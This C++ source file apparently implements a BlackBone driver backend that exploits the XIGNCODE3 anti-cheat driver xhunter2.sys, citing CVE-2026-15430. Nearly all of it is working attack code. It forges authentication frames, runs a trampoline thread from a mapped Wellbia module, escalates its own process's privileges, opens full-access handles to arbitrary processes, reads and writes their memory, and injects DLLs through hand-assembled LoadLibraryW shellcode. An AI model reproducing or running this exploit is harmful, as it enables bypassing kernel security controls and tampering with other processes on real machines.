#include "DriverControl.h"
#include "../Misc/Utils.h"
#include "../Misc/Trace.hpp"
#include "../Misc/DynImport.h"

#ifndef IDR_WBMF
#define IDR_WBMF 154
#endif

#include <3rd_party/VersionApi.h>
#include <vector>

namespace blackbone
{

// ---------------------------------------------------------------------------
// xhunter2.sys backend (Wellbia XIGNCODE3, CVE-2026-15430)
//
// Three-layer auth bypass:
//   1. WBMF RSA fingerprint at IRP_MJ_CREATE -> map Wellbia's wbmf_module and
//      run the open on a thread whose start address lives inside that PE.
//   2. WBCC per-request blob with count=0 (chain iteration returns success).
//   3. PID flag gate -> cmd 777 + 779 + 775 (flags 0xC0000008).
//
// Transport is IRP_MJ_WRITE with an 1184-byte LCG-XOR encrypted frame. Device has
// no DOS symlink; it is opened with NtCreateFile(\Device\xhunter2, EA=WBCT).
// ---------------------------------------------------------------------------

#define XH2_SVC_NAME    L"xhunter2"
#define XH2_FILE_NAME   L"xhunter2.sys"
#define XH2_DEVICE      L"\\Device\\xhunter2"

#define REQ_SZ          1184
#define RESP_SZ         786
#define SEED_KEY        0x41414141u
#define MAGIC_XOR       0x70506202u
#define OPCODE_OFF      36
#define RESP_PTR_OFF    40
#define WBCC_OFF        48
#define WBCC_LEN        536
#define ARG_OFF         584

#define CMD_REGISTER    777
#define CMD_FLAG_30     779
#define CMD_SET_FLAGS   775
#define CMD_OPEN_PROC   785
#define CMD_INJECT_INIT 801
#define CMD_INJECT      820

#define PROC_ALL_ACCESS_ 0x1FFFFF

#define WBCT_LEN 536
#define EA_HDR   13
#define EA_TOTAL (EA_HDR + WBCT_LEN)

namespace
{
    void xor_crypt( BYTE* buf, size_t from, size_t to, uint32_t seed )
    {
        uint32_t s = seed;
        for (size_t i = from; i < to; i++)
        {
            s = 1664525u * s + 1013904223u;
            buf[i] ^= static_cast<BYTE>( (s >> 23) & 0xFF );
        }
    }

    struct OpenArgs { const BYTE* ea; ULONG eaLen; wchar_t* path; USHORT pathLen; };
    OpenArgs g_open;
    HANDLE  g_dev = NULL;
    NTSTATUS g_openStatus = 0x7FFFFFFF;

    typedef struct _UNICODE_STRING_ { USHORT Length, MaxLength; wchar_t* Buffer; } UNI;
    typedef struct _OBJECT_ATTRIBUTES_ {
        ULONG Length; HANDLE Root; UNI* Name; ULONG Attributes;
        void* SecurityDescriptor; void* SecurityQualityOfService;
    } OA;

    typedef NTSTATUS( NTAPI* NtCreateFile_t )( HANDLE*, ULONG, OA*, void*, void*, ULONG, ULONG, ULONG, ULONG, void*, ULONG );

    NTSTATUS NTAPI OpenWorker( void* )
    {
        HMODULE nt = GetModuleHandleW( L"ntdll.dll" );
        auto pNtCreateFile = reinterpret_cast<NtCreateFile_t>( GetProcAddress( nt, "NtCreateFile" ) );
        if (!pNtCreateFile) { g_openStatus = 0xC0000002; return 0; }

        UNI us = { g_open.pathLen, g_open.pathLen, g_open.path };
        OA oa = { sizeof( OA ), NULL, &us, 0x40, NULL, NULL };
        BYTE iosb[16] = { 0 };
        HANDLE h = NULL;

        g_openStatus = pNtCreateFile( &h, 0xC0100000u, &oa, iosb, NULL, 0, 0, 1 /*FILE_OPEN*/, 0x20, (void*)g_open.ea, g_open.eaLen );
        g_dev = h;
        return 0;
    }

    BYTE*    g_cmdReq = nullptr;
    BYTE*    g_cmdResp = nullptr;
    HANDLE   g_cmdDev = NULL;
    NTSTATUS g_cmdStatus = 0x7FFFFFFF;

    NTSTATUS NTAPI CmdWorker( void* )
    {
        DWORD written = 0;
        if (!WriteFile( g_cmdDev, g_cmdReq, REQ_SZ, &written, NULL ))
            g_cmdStatus = LastNtStatus();
        else
            g_cmdStatus = *reinterpret_cast<uint32_t*>(g_cmdResp + 36);
        return 0;
    }
}

DriverControl::DriverControl() { memset( _resp, 0, sizeof( _resp ) ); }
DriverControl::~DriverControl() { }

DriverControl& DriverControl::Instance()
{
    static DriverControl instance;
    return instance;
}

void DriverControl::BuildWbcc( ULONGLONG peBase )
{
    memset( _wbcc, 0, sizeof( _wbcc ) );
    memcpy( _wbcc, "WBCC", 4 );
    *(uint16_t*)(_wbcc + 4) = WBCC_LEN;
    *(uint16_t*)(_wbcc + 6) = 1;
    *(ULONGLONG*)(_wbcc + 16) = peBase;
}

NTSTATUS DriverControl::XhCmd( DWORD opcode, const std::function<void( BYTE* )>& fill, DWORD* outStatus, ULONGLONG* outValue )
{
    if (_hDriver == INVALID_HANDLE_VALUE || !_pe)
        return STATUS_DEVICE_DOES_NOT_EXIST;

    static BYTE req[REQ_SZ];
    memset( req, 0, sizeof( req ) );
    memset( _resp, 0, sizeof( _resp ) );

    *(uint32_t*)(req + 24) = REQ_SZ;
    *(uint32_t*)(req + 28) = MAGIC_XOR ^ SEED_KEY;
    *(uint32_t*)(req + 32) = SEED_KEY;
    *(uint32_t*)(req + OPCODE_OFF) = opcode;
    *(ULONGLONG*)(req + RESP_PTR_OFF) = reinterpret_cast<ULONGLONG>(_resp);
    memcpy( req + WBCC_OFF, _wbcc, WBCC_LEN );

    if (fill)
        fill( req );

    // encrypt from opcode onward, seeded from key field
    uint32_t sk = *(uint32_t*)(req + 32);
    uint32_t seed = 1864026567u - 1640531535u * (sk ^ 0x7B85F243u);
    xor_crypt( req, OPCODE_OFF, REQ_SZ, seed );

    DWORD written = 0;
    g_cmdReq = req; g_cmdResp = _resp; g_cmdDev = _hDriver; g_cmdStatus = 0x7FFFFFFF;
    HANDLE th = CreateThread( nullptr, 0, reinterpret_cast<LPTHREAD_START_ROUTINE>(reinterpret_cast<BYTE*>(_pe) + 0x580), nullptr, 0, nullptr );
    if (th) { WaitForSingleObject( th, INFINITE ); CloseHandle( th ); }
    (void)written;

    xor_crypt( _resp, OPCODE_OFF, RESP_SZ, 1864026567u - 1640531535u * (SEED_KEY ^ 0x847A0DBCu) );

    if (!NT_SUCCESS( g_cmdStatus ))
        return g_cmdStatus;

    DWORD status = *(uint32_t*)(_resp + 36);
    if (outStatus) *outStatus = status;
    if (outValue)  *outValue = *(ULONGLONG*)(_resp + 40);
    return static_cast<NTSTATUS>(status);
}

NTSTATUS DriverControl::MapWbmf()
{
    HANDLE dbg = CreateFileW( L"C:\\test\\x2dbg.txt", FILE_APPEND_DATA, FILE_SHARE_READ | FILE_SHARE_WRITE, NULL, OPEN_ALWAYS, 0, NULL );
    auto D = [&]( const char* s, unsigned long v ) { if (dbg != INVALID_HANDLE_VALUE) { char b[128] = {0}; int n = wsprintfA( b, "%s=%lu\n", s, v ); DWORD w=0; WriteFile(dbg,b,n,&w,NULL); } };

    HRSRC ri = FindResourceW( NULL, MAKEINTRESOURCEW( IDR_WBMF ), L"DRIVER" );
    D( "findres", (unsigned long)(ULONGLONG)ri );
    if (!ri) { if (dbg!=INVALID_HANDLE_VALUE) CloseHandle(dbg); return STATUS_NOT_FOUND; }
    DWORD sz = SizeofResource( NULL, ri );
    D( "ressize", sz );
    if (!sz) { if (dbg!=INVALID_HANDLE_VALUE) CloseHandle(dbg); return STATUS_INVALID_IMAGE_FORMAT; }
    BYTE* data = reinterpret_cast<BYTE*>(LockResource( LoadResource( NULL, ri ) ));
    D( "lockres", (unsigned long)(ULONGLONG)data );
    if (!data || sz < 0x100) { if (dbg!=INVALID_HANDLE_VALUE) CloseHandle(dbg); return STATUS_INVALID_IMAGE_FORMAT; }

    DWORD lfanew = *(uint32_t*)(data + 0x3C);
    DWORD imgBase = *(uint32_t*)(data + lfanew + 52);
    DWORD soi = *(uint32_t*)(data + lfanew + 80);
    if (!soi || soi > 0x10000000) return STATUS_INVALID_IMAGE_FORMAT;

    void* p = VirtualAlloc( reinterpret_cast<void*>(imgBase), soi, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE );
    if (!p) p = VirtualAlloc( nullptr, soi, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE );
    if (!p) return STATUS_NO_MEMORY;

    memcpy( p, data, sz < soi ? sz : soi );
    BYTE* pe = reinterpret_cast<BYTE*>(p);

    if (memcmp( pe + 0x290A0, "WBMF", 4 ) != 0)
    {
        D( "wbmfmagic", 0 );
        VirtualFree( p, 0, MEM_RELEASE );
        if (dbg!=INVALID_HANDLE_VALUE) CloseHandle(dbg);
        return STATUS_INVALID_IMAGE_FORMAT;
    }

    _pe = p;
    _peSize = soi;
    D( "mapped", (unsigned long)(ULONGLONG)p );
    if (dbg!=INVALID_HANDLE_VALUE) CloseHandle(dbg);
    return STATUS_SUCCESS;
}

NTSTATUS DriverControl::OpenDevice()
{
    if (_pe)
        return STATUS_SUCCESS;

    NTSTATUS st = MapWbmf();
    if (!NT_SUCCESS( st ))
        return st;

    BYTE* pe = reinterpret_cast<BYTE*>(_pe);
    ULONGLONG peBase = reinterpret_cast<ULONGLONG>(_pe);

    // trampoline at pe+0x500: jmp [rip+0] -> OpenWorker
    BYTE tramp[14] = { 0xFF, 0x25, 0,0,0,0 };
    ULONGLONG target = reinterpret_cast<ULONGLONG>(&OpenWorker);
    memcpy( tramp + 6, &target, 8 );
    memcpy( pe + 0x500, tramp, sizeof( tramp ) );
    ULONGLONG cmdT = reinterpret_cast<ULONGLONG>(&CmdWorker);
    memcpy( tramp + 6, &cmdT, 8 );
    memcpy( pe + 0x580, tramp, sizeof( tramp ) );

    // WBCT extended attribute
    BYTE ea[EA_TOTAL] = { 0 };
    ea[5] = 4;
    *(uint16_t*)(ea + 6) = WBCT_LEN;
    memcpy( ea + 8, "WBCT\0", 5 );
    BYTE* w = ea + EA_HDR;
    memcpy( w, "WBCT", 4 );
    *(uint16_t*)(w + 4) = WBCT_LEN;
    *(uint16_t*)(w + 6) = 2;
    *(ULONGLONG*)(w + 16) = peBase;
    *(ULONGLONG*)(w + 24) = peBase;

    wchar_t path[] = XH2_DEVICE;
    g_open = { ea, EA_TOTAL, path, static_cast<USHORT>(wcslen( path ) * 2) };
    g_dev = NULL; g_openStatus = 0x7FFFFFFF;

    DWORD old = 0;
    VirtualProtect( _pe, _peSize, PAGE_EXECUTE_READ, &old );

    HANDLE th = CreateThread( nullptr, 0, reinterpret_cast<LPTHREAD_START_ROUTINE>(pe + 0x500), nullptr, 0, nullptr );
    if (th) { WaitForSingleObject( th, INFINITE ); CloseHandle( th ); }

    VirtualProtect( _pe, _peSize, PAGE_EXECUTE_READ, &old );

    if (!NT_SUCCESS( g_openStatus ) || !g_dev)
    {
        HANDLE dbg = CreateFileW( L"C:\\test\\x2dbg.txt", FILE_APPEND_DATA, FILE_SHARE_READ | FILE_SHARE_WRITE, NULL, OPEN_ALWAYS, 0, NULL );
        if (dbg != INVALID_HANDLE_VALUE) { char b[96] = {0}; int n = wsprintfA( b, "open fail pe=%p status=0x%08X dev=%p\n", _pe, g_openStatus, g_dev ); DWORD w=0; WriteFile(dbg,b,n,&w,NULL); CloseHandle(dbg); }
        VirtualFree( _pe, 0, MEM_RELEASE );
        _pe = nullptr;
        return g_openStatus;
    }

    _hDriver = g_dev;
    BuildWbcc( peBase );
    Escalate();
    return STATUS_SUCCESS;
}

NTSTATUS DriverControl::Escalate()
{
    DWORD pid = GetCurrentProcessId();
    DWORD s777=0, s779=0, s775=0;
    XhCmd( CMD_REGISTER, nullptr, &s777, nullptr );

    BYTE buf[64] = { 0 };
    XhCmd( CMD_FLAG_30, [&]( BYTE* r ) {
        *(ULONGLONG*)(r + ARG_OFF) = reinterpret_cast<ULONGLONG>(buf);
        *(uint32_t*)(r + ARG_OFF + 8) = 64;
    }, &s779, nullptr );

    XhCmd( CMD_SET_FLAGS, [&]( BYTE* r ) {
        *(uint32_t*)(r + ARG_OFF) = pid;
        *(uint32_t*)(r + ARG_OFF + 4) = 8;
    }, &s775, nullptr );

    HANDLE dbg = CreateFileW( L"C:\\test\\x2dbg.txt", FILE_APPEND_DATA, FILE_SHARE_READ|FILE_SHARE_WRITE, NULL, OPEN_ALWAYS, 0, NULL );
    if (dbg != INVALID_HANDLE_VALUE) { char b[96]={0}; int n=wsprintfA(b,"esc 777=0x%X 779=0x%X 775=0x%X\n",s777,s779,s775); DWORD w=0; WriteFile(dbg,b,n,&w,NULL); CloseHandle(dbg); }

    return static_cast<NTSTATUS>(s775);
}

HANDLE DriverControl::GetTargetHandle( DWORD pid )
{
    auto it = _targets.find( pid );
    if (it != _targets.end())
        return it->second;

    DWORD st = 0; ULONGLONG handle = 0;
    XhCmd( CMD_OPEN_PROC, [&]( BYTE* r ) {
        *(uint32_t*)(r + ARG_OFF) = pid;
        *(uint32_t*)(r + ARG_OFF + 4) = PROC_ALL_ACCESS_;
    }, &st, &handle );

    if (!NT_SUCCESS( static_cast<NTSTATUS>(st) ) || !handle)
        return NULL;

    _targets[pid] = reinterpret_cast<HANDLE>(handle);
    return reinterpret_cast<HANDLE>(handle);
}

NTSTATUS DriverControl::EnsureLoaded( const std::wstring& path )
{
    if (_hDriver && _pe)
        return STATUS_SUCCESS;

    // Try the device first (it may already be loaded by the SCM)
    if (!_pe)
    {
        NTSTATUS openStatus = OpenDevice();
        if (NT_SUCCESS( openStatus ))
            return _loadStatus = STATUS_SUCCESS;
    }

    if (!_hDriver)
    {
        std::wstring p = path.empty() ? (Utils::GetExeDirectory() + L"\\" + XH2_FILE_NAME) : path;
        NTSTATUS st = LoadDriver( XH2_SVC_NAME, p );
        if (!NT_SUCCESS( st ) && st != static_cast<NTSTATUS>(0xC000010E) )
            return st;

        NTSTATUS o = OpenDevice();
        if (NT_SUCCESS( o ))
            return _loadStatus = STATUS_SUCCESS;
        return o;
    }

    NTSTATUS st = OpenDevice();
    if (!NT_SUCCESS( st ))
        return st;

    return _loadStatus = STATUS_SUCCESS;
}

NTSTATUS DriverControl::Reload( std::wstring path )
{
    Unload();
    return EnsureLoaded( path );
}

NTSTATUS DriverControl::Unload()
{
    _targets.clear();
    if (_hDriver) { CloseHandle( _hDriver ); _hDriver.reset(); }
    if (_pe) { VirtualFree( _pe, 0, MEM_RELEASE ); _pe = nullptr; }
    return UnloadDriver( XH2_SVC_NAME );
}

NTSTATUS DriverControl::MapMemory( DWORD, const std::wstring&, bool, MapMemoryResult& ) { return STATUS_NOT_IMPLEMENTED; }
NTSTATUS DriverControl::MapMemoryRegion( DWORD, ptr_t, uint32_t, MapMemoryRegionResult& ) { return STATUS_NOT_IMPLEMENTED; }
NTSTATUS DriverControl::UnmapMemory( DWORD ) { return STATUS_NOT_IMPLEMENTED; }
NTSTATUS DriverControl::UnmapMemoryRegion( DWORD, ptr_t, uint32_t ) { return STATUS_NOT_IMPLEMENTED; }
NTSTATUS DriverControl::DisableDEP( DWORD ) { return STATUS_SUCCESS; }
NTSTATUS DriverControl::ProtectProcess( DWORD, PolicyOpt, PolicyOpt, PolicyOpt ) { return STATUS_SUCCESS; }
NTSTATUS DriverControl::PromoteHandle( DWORD pid, HANDLE, DWORD ) { GetTargetHandle( pid ); return STATUS_SUCCESS; }

NTSTATUS DriverControl::AllocateMem( DWORD pid, ptr_t& base, ptr_t& size, DWORD type, DWORD protection, bool )
{
    HANDLE p = GetTargetHandle( pid );
    if (!p) return STATUS_INVALID_HANDLE;
    PVOID r = VirtualAllocEx( p, reinterpret_cast<PVOID>(base), size, type, protection );
    if (!r) { size = base = 0; return LastNtStatus(); }
    base = reinterpret_cast<ptr_t>(r);
    return STATUS_SUCCESS;
}

NTSTATUS DriverControl::FreeMem( DWORD pid, ptr_t base, ptr_t size, DWORD type )
{
    HANDLE p = GetTargetHandle( pid );
    if (!p) return STATUS_INVALID_HANDLE;
    return VirtualFreeEx( p, reinterpret_cast<PVOID>(base), size, type ) ? STATUS_SUCCESS : LastNtStatus();
}

NTSTATUS DriverControl::ReadMem( DWORD pid, ptr_t base, ptr_t size, PVOID buffer )
{
    HANDLE p = GetTargetHandle( pid );
    if (!p) return STATUS_INVALID_HANDLE;
    SIZE_T rd = 0;
    return ReadProcessMemory( p, reinterpret_cast<LPCVOID>(base), buffer, size, &rd ) ? STATUS_SUCCESS : LastNtStatus();
}

NTSTATUS DriverControl::WriteMem( DWORD pid, ptr_t base, ptr_t size, PVOID buffer )
{
    HANDLE p = GetTargetHandle( pid );
    if (!p) return STATUS_INVALID_HANDLE;
    SIZE_T wr = 0;
    return WriteProcessMemory( p, reinterpret_cast<PVOID>(base), buffer, size, &wr ) ? STATUS_SUCCESS : LastNtStatus();
}

NTSTATUS DriverControl::ProtectMem( DWORD pid, ptr_t base, ptr_t size, DWORD protection )
{
    HANDLE p = GetTargetHandle( pid );
    if (!p) return STATUS_INVALID_HANDLE;
    DWORD old = 0;
    return VirtualProtectEx( p, reinterpret_cast<PVOID>(base), size, protection, &old ) ? STATUS_SUCCESS : LastNtStatus();
}

static std::vector<BYTE> BuildLL( const std::wstring& path, uint32_t& sentinel )
{
    BYTE* proc = reinterpret_cast<BYTE*>(GetProcAddress( GetModuleHandleW( L"kernel32.dll" ), "LoadLibraryW" ));

    HMODULE com = GetModuleHandleW( L"combase.dll" );
    if (!com) com = LoadLibraryW( L"combase.dll" );
    BYTE* coInit = com ? reinterpret_cast<BYTE*>(GetProcAddress( com, "CoInitializeEx" )) : nullptr;

    std::vector<BYTE> sc;
    // sub rsp,28 ; xor ecx,ecx ; mov edx,2 ; mov rax,CoInitializeEx ; call rax
    // lea rcx,[rip+path] ; mov rax,LoadLibraryW ; call rax ; add rsp,28 ; ret ; path
    BYTE pre[47] = {
        0x48,0x83,0xEC,0x28,
        0x33,0xC9,
        0xBA,0x02,0x00,0x00,0x00,
        0x48,0xB8, 0,0,0,0,0,0,0,0,
        0xFF,0xD0,
        0x48,0x8D,0x0D,0x11,0x00,0x00,0x00,
        0x48,0xB8, 0,0,0,0,0,0,0,0,
        0xFF,0xD0,
        0x48,0x83,0xC4,0x28,
        0xC3
    };
    ULONGLONG ca = reinterpret_cast<ULONGLONG>(coInit);
    ULONGLONG a  = reinterpret_cast<ULONGLONG>(proc);
    memcpy( pre + 13, &ca, 8 );
    memcpy( pre + 32, &a, 8 );
    sc.assign( pre, pre + sizeof( pre ) );
    const BYTE* p = reinterpret_cast<const BYTE*>(path.c_str());
    for (size_t i = 0; i < (path.size() + 1) * sizeof( wchar_t ); i++) sc.push_back( p[i] );
    sentinel = static_cast<uint32_t>(sc.size());
    sc.push_back( 0 ); sc.push_back( 0 ); sc.push_back( 0 ); sc.push_back( 0 );
    return sc;
}

NTSTATUS DriverControl::InjectDll( DWORD pid, const std::wstring& path, InjectType, uint32_t, const std::wstring&, bool, bool, bool )
{
    if (_hDriver == INVALID_HANDLE_VALUE || !_pe)
        return STATUS_DEVICE_DOES_NOT_EXIST;

    DWORD st = 0;
    DWORD s801 = 0;
    XhCmd( CMD_INJECT_INIT, nullptr, &s801, nullptr );

    uint32_t sentinel = 0;
    std::vector<BYTE> sc = BuildLL( path, sentinel );

    XhCmd( CMD_INJECT, [&]( BYTE* r ) {
        *(ULONGLONG*)(r + ARG_OFF + 8)  = pid;
        *(ULONGLONG*)(r + ARG_OFF + 24) = reinterpret_cast<ULONGLONG>(sc.data());
        *(uint32_t*)(r + ARG_OFF + 32)  = static_cast<uint32_t>(sc.size());
        *(uint32_t*)(r + ARG_OFF + 36)  = 0;
        *(uint32_t*)(r + ARG_OFF + 40)  = sentinel;
        r[ARG_OFF + 44] = 0x02;
    }, &st, nullptr );

    { HANDLE dbg=CreateFileW(L"C:\\test\\x2dbg.txt",FILE_APPEND_DATA,FILE_SHARE_READ|FILE_SHARE_WRITE,NULL,OPEN_ALWAYS,0,NULL); if(dbg!=INVALID_HANDLE_VALUE){char b[96]={0};int n=wsprintfA(b,"inj 801=0x%X 820=0x%X\n",s801,st);DWORD w=0;WriteFile(dbg,b,n,&w,NULL);CloseHandle(dbg);} }

    if (st == 0xE01AF119u || NT_SUCCESS( static_cast<NTSTATUS>(st) ))
        return STATUS_SUCCESS;
    return static_cast<NTSTATUS>(st);
}

NTSTATUS DriverControl::MmapDll( DWORD pid, const std::wstring& path, KMmapFlags, uint32_t, const std::wstring& )
{
    return InjectDll( pid, path, IT_Thread );
}

NTSTATUS DriverControl::MmapDll( DWORD, void*, uint32_t, bool, KMmapFlags, uint32_t, const std::wstring& ) { return STATUS_NOT_IMPLEMENTED; }
NTSTATUS DriverControl::MMapDriver( const std::wstring& ) { return STATUS_NOT_IMPLEMENTED; }
NTSTATUS DriverControl::ConcealVAD( DWORD, ptr_t, uint32_t ) { return STATUS_SUCCESS; }
NTSTATUS DriverControl::UnlinkHandleTable( DWORD ) { return STATUS_SUCCESS; }

NTSTATUS DriverControl::EnumMemoryRegions( DWORD pid, std::vector<MEMORY_BASIC_INFORMATION64>& regions )
{
    HANDLE p = GetTargetHandle( pid );
    if (!p) return STATUS_INVALID_HANDLE;
    regions.clear();
    MEMORY_BASIC_INFORMATION mbi = { 0 };
    ptr_t a = 0;
    while (VirtualQueryEx( p, reinterpret_cast<LPCVOID>(a), &mbi, sizeof( mbi ) ) == sizeof( mbi ))
    {
        MEMORY_BASIC_INFORMATION64 e = { 0 };
        e.AllocationBase = reinterpret_cast<ULONGLONG>(mbi.AllocationBase);
        e.AllocationProtect = mbi.AllocationProtect;
        e.BaseAddress = reinterpret_cast<ULONGLONG>(mbi.BaseAddress);
        e.Protect = mbi.Protect;
        e.RegionSize = mbi.RegionSize;
        e.State = mbi.State;
        e.Type = mbi.Type;
        regions.push_back( e );
        ptr_t n = reinterpret_cast<ptr_t>(mbi.BaseAddress) + mbi.RegionSize;
        if (n <= a) break;
        a = n;
    }
    return STATUS_SUCCESS;
}

NTSTATUS DriverControl::LoadDriver( const std::wstring& svcName, const std::wstring& path )
{
    UNICODE_STRING Ustr;
    if (!path.empty() && PrepareDriverRegEntry( svcName, path ) != 0)
        return LastNtStatus();
    std::wstring regPath = L"\\registry\\machine\\SYSTEM\\CurrentControlSet\\Services\\" + svcName;
    SAFE_CALL( RtlInitUnicodeString, &Ustr, regPath.c_str() );
    return SAFE_NATIVE_CALL( NtLoadDriver, &Ustr );
}

NTSTATUS DriverControl::UnloadDriver( const std::wstring& svcName )
{
    UNICODE_STRING Ustr = { 0 };
    std::wstring regPath = L"\\registry\\machine\\SYSTEM\\CurrentControlSet\\Services\\" + svcName;
    SAFE_CALL( RtlInitUnicodeString, &Ustr, regPath.c_str() );
    NTSTATUS st = SAFE_NATIVE_CALL( NtUnloadDriver, &Ustr );
    SHDeleteKeyW( HKEY_LOCAL_MACHINE, (L"SYSTEM\\CurrentControlSet\\Services\\" + svcName).c_str() );
    return st;
}

LSTATUS DriverControl::PrepareDriverRegEntry( const std::wstring& svcName, const std::wstring& path )
{
    RegHandle root, key;
    DWORD type = 1;
    WCHAR img[MAX_PATH] = { 0 };
    swprintf_s( img, ARRAYSIZE( img ), L"\\??\\%s", path.c_str() );
    LSTATUS st = RegOpenKeyW( HKEY_LOCAL_MACHINE, L"system\\CurrentControlSet\\Services", &root );
    if (st) return st;
    st = RegCreateKeyW( root, svcName.c_str(), &key );
    if (st) return st;
    st = RegSetValueExW( key, L"ImagePath", 0, REG_SZ, reinterpret_cast<const BYTE*>(img), static_cast<DWORD>(sizeof( WCHAR ) * (wcslen( img ) + 1)) );
    if (st) return st;
    return RegSetValueExW( key, L"Type", 0, REG_DWORD, reinterpret_cast<const BYTE*>(&type), sizeof( type ) );
}

}
